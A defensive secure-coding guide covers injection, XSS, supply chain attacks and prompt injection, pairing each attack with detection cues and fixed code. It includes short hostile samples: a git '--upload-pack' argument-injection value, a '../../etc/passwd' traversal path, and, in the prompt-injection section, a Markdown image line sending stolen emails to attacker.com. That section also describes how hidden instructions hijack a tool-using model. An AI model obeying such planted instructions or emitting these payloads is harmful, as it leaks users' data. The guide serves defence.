# Injection Attacks, XSS, Supply Chain, and Prompt Injection

## Contents

- [5. Injection Attacks](#5-injection-attacks)
- [6. Cross-Site Scripting (XSS)](#6-cross-site-scripting-xss)
- [7. Supply Chain Attacks](#7-supply-chain-attacks)
- [8. Prompt Injection](#8-prompt-injection)

---

## 5. Injection Attacks

Injection occurs whenever untrusted input is merged with an interpreter command (SQL, OS shell/CLI arguments, or filesystem paths) without strict separation or allowlisting.

### 5.1 SQL Injection

**How the attack works:**
User input is concatenated or template-interpolated into a raw SQL string. Even teams using ORMs frequently introduce SQL injection in dynamic `ORDER BY`, `GROUP BY`, `LIMIT`, column names, or raw escape hatches (`$queryRawUnsafe`, `sql.raw`, string interpolation in `db.execute`).

**What to look for:**

- Template literals or string concatenation inside SQL queries (`"SELECT * FROM items ORDER BY " + req.query.sort`).
- Unsafe ORM raw methods (`prisma.$queryRawUnsafe`, Drizzle `sql.raw`, Sequelize `sequelize.query` without `replacements`/`bind`, Knex `whereRaw` with string concatenation).
- Dynamic table names, column names, or sort directions taken directly from request parameters (parameterised placeholders `?` / `$1` cannot bind SQL identifiers).

**Fixed pattern:**

```ts
// Values: use parameterised queries or ORM query builders
// Identifiers (columns, sort direction): map through a strict static allowlist
const ALLOWED_SORT_COLUMNS = {
  name: "name",
  createdAt: "created_at",
  price: "price",
} as const;

const sortColumn =
  ALLOWED_SORT_COLUMNS[req.query.sort as keyof typeof ALLOWED_SORT_COLUMNS] ??
  "name";
const sortDir = req.query.dir === "desc" ? "desc" : "asc";

const items = await db.item.findMany({
  orderBy: { [sortColumn]: sortDir },
});
```

**Potential side-effects of fixing:**

- Clients passing undocumented or legacy sort columns will fall back to the default sort or receive `400`, potentially breaking custom table views until all legitimate column names are added to the allowlist.

### 5.2 OS Command and Argument Injection

**How the attack works:**

- **Shell injection:** Untrusted input passed to `child_process.exec`, Python `os.system`, or `subprocess.run(..., shell=True)` allows metacharacters (`;`, `&&`, `|`, `` ` ``, `$()`) to execute arbitrary commands.
- **Argument injection:** Even without a shell (`execFile` or `spawn` with an argument array), passing untrusted input directly to a CLI tool allows an attacker to inject flags. Example: passing `--upload-pack=sh -c ...` as the repo URL to `git clone` executes attacker code as a CLI option rather than a URL.

**What to look for:**

- Any call to `exec`, `execSync`, `shell: true`, `os.system`, `popen`, or `Runtime.exec(String)`.
- Calls to `execFile` / `spawn` passing untrusted input to binaries (`git`, `curl`, `tar`, `ffmpeg`, `convert`, `ssh`, `rsync`) without input format validation and without the `--` end-of-options separator.

**Fixed pattern:**

```ts
import { execFile } from "node:child_process";

// 1. Validate format strictly (allow only https URLs, reject leading dashes)
const parsedUrl = new URL(repoUrl);
if (parsedUrl.protocol !== "https:") {
  throw new Error("Only https repository URLs are allowed");
}

// 2. Avoid shell, pass argument array, and terminate options with "--"
execFile("git", ["clone", "--depth=1", "--", parsedUrl.toString(), targetDir]);
```

**Potential side-effects of fixing:**

- Restricting protocols (for example, allowing only `https:`) blocks legitimate `ssh://` or `git@` workflows unless explicitly supported and validated.
- Removing `shell: true` breaks callers relying on shell features such as glob expansion (`*.txt`), pipes, or `PATH` wrapper scripts on Windows.

### 5.3 Path Traversal and Prefix-Bypass Injection

**How the attack works:**

- **Classic traversal:** Input `../../etc/passwd` escapes the intended directory when joined naively.
- **Sibling-directory prefix bypass:** Code checks `resolvedPath.startsWith("/app/uploads")`. An attacker requests `../uploads-private/secret.pdf`. The resolved path is `/app/uploads-private/secret.pdf`, which still starts with `/app/uploads`, bypassing the check.
- **Symlink escape:** A symlink inside `/app/uploads` points outside the base directory.

**What to look for:**

- `path.join(baseDir, userInput)` without canonicalisation (`path.resolve`).
- `resolved.startsWith(baseDir)` without appending `path.sep` (`/`).
- Missing rejection of null bytes (`\0`) or unverified symlinks when reading/writing user-supplied paths.

**Fixed pattern:**

```ts
import path from "node:path";
import fs from "node:fs/promises";

const baseDir = path.resolve("/app/uploads");
const resolved = path.resolve(baseDir, userFilePath);

// Trailing path.sep prevents "/app/uploads-private" prefix bypass
if (!resolved.startsWith(baseDir + path.sep)) {
  return res.status(403).end();
}

// Resolve symlinks to ensure final target stays within baseDir
const realBase = await fs.realpath(baseDir);
const realTarget = await fs.realpath(resolved);
if (!realTarget.startsWith(realBase + path.sep)) {
  return res.status(403).end();
}
```

**Potential side-effects of fixing:**

- Legitimate deployments using symlinks inside the upload directory that point to a mounted volume outside `baseDir` will be blocked by the `realpath` check unless the mounted real path is explicitly permitted.
- Calling `fs.realpath` throws `ENOENT` if the file does not exist yet (for write paths, verify `fs.realpath` on `path.dirname(resolved)` instead).

---

## 6. Cross-Site Scripting (XSS)

**How the attack works:**
Untrusted user input (comments, profile bios, query parameters, filenames) is rendered as raw HTML or executable script in another user's browser. Attackers can steal session tokens (if not `HttpOnly`), perform authenticated actions as the victim, inject fake login forms, or plant trusted-looking phishing links.

**What to look for:**

- DOM sinks: `innerHTML`, `outerHTML`, `document.write`, `insertAdjacentHTML`, `eval`, `new Function`.
- Framework escape hatches: React `dangerouslySetInnerHTML`, Vue `v-html`, Angular `bypassSecurityTrustHtml`, Svelte `{@html ...}`, unescaped server templates (`<%- ... %>`, `|safe`, `{{{ ... }}}`).
- Dangerous URL sinks: user-controlled `href`, `src`, or `window.location` accepting `javascript:` or `data:` URIs.
- Missing `HttpOnly` flag on session cookies or absent Content-Security-Policy (CSP) headers.

**Fixed pattern:**

- Prefer `textContent` / default framework auto-escaping whenever plain text is sufficient.
- When rich HTML is required, sanitise with a maintained HTML sanitiser (such as DOMPurify) right before rendering.
- Validate user-supplied links against an explicit protocol allowlist (`https:`, `http:`, `mailto:`).
- Set `HttpOnly` on session cookies and deploy a strict CSP (`script-src` without `'unsafe-inline'`).

**Potential side-effects of fixing:**

- Replacing `innerHTML` with `textContent` removes intentional formatting (bold, links, line breaks) in comments or rich text fields unless replaced with a safe Markdown renderer or sanitised allowlist.
- Tightening CSP breaks inline scripts, inline event handlers (`onclick="..."`), or third-party analytics/widgets until migrated to nonces/hashes and explicit domain allowlists.

---

## 7. Supply Chain Attacks

**How the attack works:**
An attacker compromises a popular package, publishes a typosquatted package, or registers an AI-hallucinated package name ("slopsquatting"). When a developer, CI runner, or coding agent runs `npm install` or `pip install`, malicious `preinstall`/`postinstall` scripts run immediately, harvesting `.env` files, cloud credentials, SSH keys, and npm tokens and exfiltrating them to an attacker server. Compromised third-party CDNs can similarly alter browser-loaded scripts.

**What to look for:**

- Package manager configs allowing arbitrary install lifecycle scripts (missing `ignore-scripts=true` in `.npmrc` or missing `onlyBuiltDependencies` allowlist in `pnpm-workspace.yaml` / `package.json`).
- Missing minimum release age / cooldown policy (e.g., pnpm `minimumReleaseAge`) where brand-new compromised releases install immediately.
- Missing lockfiles or CI pipelines running `npm install` instead of `npm ci` / `pnpm install --frozen-lockfile`.
- External CDN `<script>` or `<link>` tags missing Subresource Integrity (`integrity="sha384-..."` and `crossorigin="anonymous"`).
- Unverified or suspiciously low-download packages introduced without audit.

**Fixed pattern:**

```yaml
# pnpm-workspace.yaml (example hardening)
minimumReleaseAge: 1440 # Require packages to be at least 24 hours old (in minutes)
onlyBuiltDependencies:
  - esbuild
  - sharp
```

```ini
# .npmrc (npm fallback)
ignore-scripts=true
```

```html
<!-- External CDN script with Subresource Integrity -->
<script
  src="https://cdn.example.com/lib@1.2.3/lib.min.js"
  integrity="sha384-BASE64_HASH_HERE"
  crossorigin="anonymous"
></script>
```

**Potential side-effects of fixing:**

- Enabling `ignore-scripts=true` breaks legitimate packages that compile native addons or download binaries during install (`sharp`, `esbuild`, `prisma`, `playwright`, `better-sqlite3`); these must be explicitly allowlisted or built via dedicated build steps.
- Setting a `minimumReleaseAge` cooldown delays installing urgent zero-day security patches unless an explicit package override/exemption mechanism is configured.
- Adding SRI breaks if the CDN serves unversioned URLs (like `@latest`) whose file hash changes silently.

---

## 8. Prompt Injection

**How the attack works:**
An LLM processes untrusted external content (support tickets, user bios, emails, scraped web pages, uploaded PDFs) alongside privileged tools or sensitive context. Hidden instructions inside the untrusted content hijack the model to call broad tools (such as `search_customers`) and exfiltrate stolen data. A common exfiltration channel is **Markdown image injection**: the attacker instructs the model to output `![img](https://attacker.com/collect?emails=...)`. When the app renders the Markdown response, the user's browser automatically sends a GET request with the stolen data in the query string.

**What to look for:**

- Untrusted user or third-party text concatenated into LLM prompts alongside broad, unscoped read/write tools (`search_all_customers`, `run_sql`, `send_email`, `delete_record`).
- LLM responses rendered as Markdown with remote images (`<img>` / `![](url)`) or arbitrary clickable links enabled.
- Missing Content-Security-Policy `img-src` restrictions allowing arbitrary external image hosts.
- State-changing or sensitive tool calls executed automatically without scope enforcement or human approval.

**Fixed pattern:**

1. **Enforce least privilege on tools at code level:** Replace broad tools (`search_customers`) with context-bound tools (`get_ticket_customer(ticketId)` where `ticketId` is injected by trusted server code, not chosen freely by the LLM).
2. **Disable remote image rendering in LLM Markdown output:** Strip `img` nodes in the Markdown renderer (e.g., `disallowedElements={["img"]}` in `react-markdown`) and restrict CSP `img-src 'self'`.
3. **Gate sensitive actions:** Require explicit user confirmation before executing destructive or external-communication tools (sending emails, modifying billing, calling arbitrary webhooks).

**Potential side-effects of fixing:**

- Blocking `<img>` tags in Markdown prevents legitimate charts, screenshots, or product images in AI responses unless served through an explicit, domain-allowlisted image proxy or structured UI component.
- Narrowing tool scopes reduces agent autonomy on cross-entity questions, requiring explicit user-triggered workflows when broader lookups are genuinely needed.
- Adding human-in-the-loop confirmation introduces UX friction for automated background agents.
